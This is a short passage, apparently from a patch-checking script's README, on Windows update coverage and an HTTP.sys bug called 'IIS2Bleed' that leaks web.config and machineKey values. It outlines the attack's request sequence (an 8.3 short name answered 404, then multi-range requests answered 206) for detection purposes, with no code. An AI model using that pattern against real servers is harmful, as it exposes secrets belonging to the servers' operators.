| Win11 26H2 | | | | KB5137299 |

Windows Server 2012 and 2012 R2 have no row in Microsoft's table: no fix is listed. The related
HTTP.sys bug CVE-2026-145705 ("IIS2Bleed") is fixed by the December Windows cumulative update,
not by the .NET update. It leaks `web.config` (including an explicit `machineKey`) over HTTP/2 or HTTP/3, and patching does not
invalidate keys that already leaked. MSRC still says it is not exploited. Talos, Unit 42, Wiz and Elastic describe the requests
(an 8.3 short name such as `WEB~1.CON` answered 404, then multi-range requests answered 206 over HTTP/2 or HTTP/3) but publish
no IPs or hashes, and the script has no IIS2Bleed detection yet (see [SOURCES.md](SOURCES.md)).
